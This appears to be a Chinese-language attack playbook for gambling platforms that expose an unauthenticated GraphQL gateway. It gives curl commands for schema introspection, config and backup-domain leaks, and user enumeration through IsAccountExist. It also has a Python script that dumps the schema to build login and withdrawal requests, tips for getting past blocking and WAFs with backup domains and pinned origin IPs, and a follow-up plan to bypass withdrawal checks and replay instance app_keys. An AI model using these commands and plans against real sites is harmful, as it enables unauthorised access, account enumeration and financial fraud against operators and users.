## 一句话
krm 系博彩平台把前端 SPA 用的 GraphQL 网关直接暴露在 `/APIV2/GraphQL`，**未挂任何鉴权**：匿名可跑完整 introspection，拿到全部代理/分成/提现写接口契约，并直接读运营配置、备用域清单、账号存在性。

## 前置条件
- 目标为 krm 系博彩站（前台 SPA，接口前缀常见 `/APIV2/`；主域被拦时优先试同品牌备用域，如 `888.*` 子域）。
- 出网可达 443；IP 国内被墙/被劫持时用 `--noproxy '*'` + `--resolve 域名:443:IP` 钉源站。
- 无需任何 Cookie / Authorization / app_key（introspection 与 Config 均为匿名可读）。
- **只读**：不要在本步发 AddWithdrawOrder / ConfirmWithdraw 等写 Mutation，先取证。

## 请求（逐条，全部 POST + `Content-Type: application/json`，body 为 `{"query":"..."}`）
```bash
H=https://888.target118.example.com/APIV2/GraphQL # 换目标实例域名
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120 Safari/537.36'

# 0) 存活 / 端点确认
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' -X POST "$H" \
 -d '{"query":"{ Ping }"}'
# 期望 200 {"data":{"Ping":"PONG"}}

# 1) 全量 mutation 清单（写接口契约）
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' -X POST "$H" \
 -d '{"query":"{ __schema{ mutationType{ fields{ name args{ name type{ name kind ofType{ name } } } } } } }"}'
# 实测 182 个：AddUserProxy / AddWithdrawOrder / ConfirmWithdraw / ModifyProxyPercent / ...

# 2) query 清单
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' -X POST "$H" \
 -d '{"query":"{ __schema{ queryType{ fields{ name } } } }"}'
# 实测 99 个

# 3) 运营配置（提现/充值时段、安全校验开关、支付网关分组、代理模式开关）
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' -X POST "$H" \
 -d '{"query":"{ Config{ sign_up_enabled service_live_link } }"}'
# 200 {"data":{"Config":{"sign_up_enabled":false,"service_live_link":"https://888.target118.example.com"}}}

# 4) 同品牌备用域清单（换域名绕过主域封禁/WAF 的入口）
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' -X POST "$H" \
 -d '{"query":"{ DomainList }"}'
# 200 5 个 https://*.ydyule*.com

# 5) 账号存在性 oracle（免登录枚举注册用户）
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: application/json' -X POST "$H" \
 -d '{"query":"{ IsAccountExist(account:\"admin\") }"}'
# 200 {"data":{"IsAccountExist":false}}
```

## 批量脚本骨架（introspection → 落盘 schema，供后续逐字段构造登录/提现请求）
```python
import json, urllib.request
H="https://<实例>/APIV2/GraphQL"
def gql(q):
 r=urllib.request.Request(H, json.dumps({"query":q}).encode,
 {"Content-Type":"application/json","User-Agent":"Mozilla/5.0"})
 return json.load(urllib.request.urlopen(r, timeout=20))
q=json.dumps({"query":"{ __schema{ types{ name kind fields{ name args{ name type{ name } } } } } }"})
open("schema.json","w").write(json.dumps(gql(q), ensure_ascii=False, indent=1))
# 再从 schema.json 里挑 Login / AddWithdrawOrder / ConfirmWithdraw 的参数表，拼真实请求
```

## 判据
- `Ping` → `PONG`：端点（含前缀 `/APIV2/`）存在且可达。
- `__schema` 返回含真实业务字段名（英文驼峰、与代理/提现/分成语义对应）：introspection 未关，契约泄露成立。
- `Config` / `DomainList` / `IsAccountExist` 返回业务 JSON 而非「未登录/无权限」占位串：鉴权确为漏挂。
- 必须做负控：无该前缀的路径（如 `/GraphQL`）、或乱造 Mutation 名，应返回 404/错误，避免把网关默认 200 误判。
- 只凭 schema/配置即定 high（暴露写接口契约 + 运营配置 + 账号 oracle）；拿到会话或成功写操作才升 critical。

## 失败/常见原因
- 直接拿 schema 名去调 Login：本 Login 在 WAF 层被关键词拦截，且 app_key 是**按实例**签发的值，必须从该实例前台 JS/配置里取，不能沿用别的站。
- 主域 403/被墙：改打 `DomainList` 里 5 个备用域之一，或 `--resolve` 钉源站 IP 后重试。
- introspection 返回 `"Introspection is not allowed"`：该实例关了 introspection，则退回按前台 SPA 打包文件里 grep 出的字段名逐条试（字段名与本报告同构）。
- 走本地代理导致 SNI 错乱/回空：加 `--noproxy '*'`。
- 误把 CDN 缓存的 200 当命中：加随机 header / 改一个参数值复测，看响应是否随查询变化。

## 后续利用方向（同任务意图）
1. 用 schema 里的 `AddWithdrawOrder` / `ConfirmWithdraw` / `ModifyProxyPercent` 参数表，判断提现是否只需要 session 侧字段（找可绕过的用户标识入参）。
2. `Config` 里的安全校验开关/提现时段，判断哪个时间段免二次校验。
3. `IsAccountExist` 枚举出真实运营号，再针对 Login 的 app_key 做实例化重放。
